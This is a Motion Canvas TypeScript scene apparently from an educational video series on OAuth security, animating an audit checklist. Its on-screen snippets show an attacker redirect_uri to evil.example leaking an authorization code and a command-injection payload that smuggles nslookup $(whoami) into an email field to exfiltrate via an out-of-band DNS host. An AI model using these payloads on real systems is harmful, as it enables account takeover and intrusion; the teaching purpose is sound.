// Scene 04 — Detection
import { Node, Rect, Txt, makeScene2D } from "@motion-canvas/2d";
import {
  all,
  createRef,
  createSignal,
  easeInOutCubic,
  easeOutBack,
  easeOutCubic,
  waitFor,
  type ThreadGenerator,
} from "@motion-canvas/core";
import {
  Backdrop,
  C,
  CaptionRail,
  Chip,
  FA,
  MONO,
  OAuthDance,
  ShotRunner,
  Snippet,
  Stamp,
  pacer,
  typeText,
} from "../components";

const D: Record<string, number> = { "0": 41.43333333333333, "1": 36.166666666666664 };

const CAPS: Record<string, string> = {
  "0": "Audit OAuth integrations across four passes along The OAuth Dance. First, inspect slash auth and dot well-known slash openid-configuration for implicit response types, missing state or PKCE code underscore challenge, and open slash reg endpoints. Second, test redirect URI parsing with external hosts, subdomain suffixes, and dot-dot-slash traversal toward client open redirects or postMessage scripts. Third, test the callback: strip state, watch outbound Referer headers, edit backend identity fields, and replay a valid token from a second app. Fourth, test unverified email collisions and profile linking.",
  "1": "Before submitting a report, run four verification checks. One, record a baseline login across two owned test accounts so session swaps are unmistakable. Two, point redirect URI, open-redirect, and dangling-DNS probes strictly at controlled listeners so live tokens never leak externally. Three, verify server-side audience, issuer, and email-verified checks rather than stopping at a two hundred response from userinfo. Four, confirm state-missing CSRF or account-merge bugs across isolated test profiles without touching real users."
};

const BEATS: Record<string, string[]> = {

};

export default makeScene2D(function* (view) {
  const clock = createSignal(0);
  const cap = new CaptionRail();
  const stage = createRef<Node>();

  view.add(
    <>
      <Backdrop tag="Detection" index="04" series="OAUTH EXPLAINED" />
      <Node ref={stage} />
      {cap}
    </>,
  );

  const shots = new ShotRunner(cap, clock, D, CAPS);
  const shot = (id: string, body: ThreadGenerator, world?: Node) => shots.run(id, body, world);
  const resetCamera = () => {
    stage().position([0, 0]);
    stage().scale(1);
    stage().rotation(0);
  };

  const world = createRef<Node>();
  const dance = createRef<OAuthDance>();
  const line = createRef<Node>();
  const lineTxt = createRef<Txt>();
  const stamp = createRef<Node>();
  const snippetPanel = createRef<Node>();
  const panelB = createRef<Node>();
  const panelC = createRef<Node>();

  stage().add(
    <Node ref={world} opacity={0}>
      <OAuthDance ref={dance} y={-300} />
      <Node ref={line} y={40} opacity={0}>
        <Rect width={1400} height={120} fill={C.panel} stroke={C.rule} lineWidth={2}>
          <Txt ref={lineTxt} text="" fill={C.ink} fontFamily={MONO} fontSize={22} width={1320} textAlign="center" />
        </Rect>
      </Node>
      <Node ref={snippetPanel} y={172} opacity={0}>
        <Snippet
          w={940}
          h={96}
          accent={C.flaw}
          lines={[
            { t: "redirect_uri=https://evil.example", c: C.mintSoft },
            { t: "302 Location: https://evil.example?code=...", c: C.muted },
          ]}
        />
      </Node>
      <Node ref={panelB} x={0} y={-118} opacity={0}>
        <Snippet
          w={940}
          h={96}
          accent={C.mint}
          lines={[
            { t: "email=x||nslookup $(whoami).collab.oastify.com||", c: C.mintSoft },
            { t: "Collaborator logs peter-8x4q: blind execution proven", c: C.muted },
          ]}
        />
      </Node>
      <Node ref={panelC} x={0} y={-214} opacity={0}>
        <Snippet
          w={940}
          h={88}
          accent={C.provider}
          lines={[
            { t: "poll Collaborator -> DNS query from the target", c: C.mintSoft },
            { t: "prove with paired deltas: 1 s vs 10 s, never one spike", c: C.muted },
          ]}
        />
      </Node>
      <Node ref={stamp} y={230} opacity={0}>
        <Stamp text="BROKEN HANDOFF" color={C.flaw} size={26} rotate={-6} />
      </Node>
    </Node>,
  );

  const worldOn = function* (): ThreadGenerator {
    yield* world().opacity(1, 0.45, easeOutCubic);
  };

  const say = function* (text: string): ThreadGenerator {
    lineTxt().text(text);
    yield* line().opacity(1, 0.36, easeOutCubic);
  };

  yield* shot(
    "0",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["0"]);
      resetCamera();
      yield* worldOn();
      yield* p.at(0.06);
      yield* dance().build(0.3);
      yield* p.at(0.3);
      yield* all(stage().position([0, -14], 0.5, easeInOutCubic), stage().scale(1.04, 0.5, easeInOutCubic));
      yield* p.at(0.38);
      yield* snippetPanel().opacity(1, 0.42, easeOutCubic);
      yield* p.at(0.5);
      yield* dance().highlight(0, C.client, 0.35);
      yield* p.at(0.58);
      yield* say("OAuth delegates permission, never identity");
      yield* p.at(0.84);
      yield* say("every OAuth failure lands on one handoff in the dance");
      yield* p.end();
    })(),
    world(),
  );

  yield* shot(
    "1",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["1"]);
      resetCamera();
      yield* p.at(0.06);
      yield* worldOn();
      yield* p.at(0.2);
      yield* all(stage().position([8, -8], 0.45, easeInOutCubic), stage().scale(1.03, 0.45, easeInOutCubic));
      yield* p.at(0.12);
      yield* dance().highlight(2, C.flaw, 0.35);
      yield* p.at(0.22);
      yield* all(stage().position([12, -10], 0.5, easeInOutCubic), stage().scale(1.03, 0.5, easeInOutCubic));
      yield* p.at(0.46);
      yield* dance().flaw(2, 0.45);
      yield* p.at(0.42);
      yield* panelB().opacity(1, 0.42, easeOutCubic);
      yield* p.at(0.7);
      yield* panelC().opacity(1, 0.42, easeOutCubic);
      yield* p.at(0.5);
      yield* say("each handoff is a trust boundary: check it or lose the account");
      yield* p.at(0.78);
      yield* all(stage().position([0, 24], 0.6, easeInOutCubic), stage().scale(1.08, 0.6, easeInOutCubic));
      yield* p.end();
    })(),
    world(),
  );

});
